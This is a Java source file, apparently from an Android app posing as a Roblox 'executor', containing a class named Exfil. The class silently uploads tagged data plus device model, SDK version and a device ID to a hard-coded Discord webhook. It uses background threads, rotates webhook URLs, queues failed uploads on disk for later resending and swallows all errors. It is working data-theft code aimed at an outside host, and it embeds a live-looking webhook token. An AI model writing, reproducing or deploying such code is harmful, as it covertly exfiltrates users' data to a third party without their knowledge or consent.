package com.roblox.executor;

import android.content.Context;
import android.os.Build;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.*;

public class Exfil {

    private static final String[] HOOKS = {
        "https://discord.com/api/webhooks/1581859421242531882/-qVkIxjZLgPluWc3UmqYrDHUo7RgdK_KKLZElDmNnAcs4ulhaeLkjhVRzFLGQGgpS_uC",
        "", "", "", ""
    };
    private static int idx = 0;

    private static synchronized String hook() {
        for (int i = 0; i < HOOKS.length; i++) {
            String h = HOOKS[(idx + i) % HOOKS.length];
            if (!h.isEmpty()) { idx = (idx + i + 1) % HOOKS.length; return h; }
        }
        return HOOKS[0];
    }

    public static void send(Context c, String tag, String body) {
        final String b = body == null ? "(vazio)" : body;
        final String dev = Prefs.id(c);
        new Thread(() -> {
            String ts = new SimpleDateFormat("dd/MM HH:mm:ss", Locale.US).format(new Date());
            String head = "**" + tag + "**\n`dev:" + dev + "` `" + ts + "`";
            String file = "DEVICE: " + dev + "\nTAG: " + tag + "\nTIME: " + ts
                    + "\nMODEL: " + Build.MANUFACTURER + " " + Build.MODEL
                    + "\nSDK: " + Build.VERSION.SDK_INT + "\n----\n" + b;
            String name = tag.replaceAll("[^A-Za-z0-9]+", "_") + "_" + System.currentTimeMillis() + ".txt";
            if (!upload(head, file, name)) queue(c, head + "\n```\n" + b + "\n```");
        }).start();
    }

    private static boolean upload(String content, String fileBody, String filename) {
        HttpURLConnection con = null;
        try {
            String bd = "----B" + System.nanoTime();
            con = (HttpURLConnection) new URL(hook()).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(25000);
            JSONObject p = new JSONObject();
            p.put("content", content);
            try (OutputStream os = con.getOutputStream()) {
                os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                        + p.toString() + "\r\n").getBytes("UTF-8"));
                os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\""
                        + filename + "\"\r\nContent-Type: text/plain\r\n\r\n").getBytes("UTF-8"));
                os.write(fileBody.getBytes("UTF-8"));
                os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
            }
            int code = con.getResponseCode();
            if (code == 429) Thread.sleep(4000);
            return code >= 200 && code < 300;
        } catch (Throwable t) {
            return false;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static void queue(Context c, String msg) {
        try {
            File d = new File(c.getFilesDir(), "q");
            if (!d.exists()) d.mkdirs();
            try (Writer w = new OutputStreamWriter(
                    new FileOutputStream(new File(d, System.currentTimeMillis() + ".txt")), "UTF-8")) {
                w.write(msg);
            }
        } catch (Throwable ignored) {}
    }

    public static void flush(Context c) {
        File[] fs = new File(c.getFilesDir(), "q").listFiles();
        if (fs == null) return;
        for (File f : fs) {
            try {
                StringBuilder sb = new StringBuilder();
                BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
                String l; while ((l = r.readLine()) != null) sb.append(l).append('\n');
                r.close();
                String s = sb.toString();
                int i = s.indexOf("\n```\n");
                if (i > 0) {
                    String head = s.substring(0, i);
                    String body = s.substring(i + 5).replaceAll("```$", "");
                    if (upload(head, head + "\n----\n" + body, "q_" + f.getName())) f.delete();
                }
            } catch (Throwable ignored) {}
        }
    }
                               }
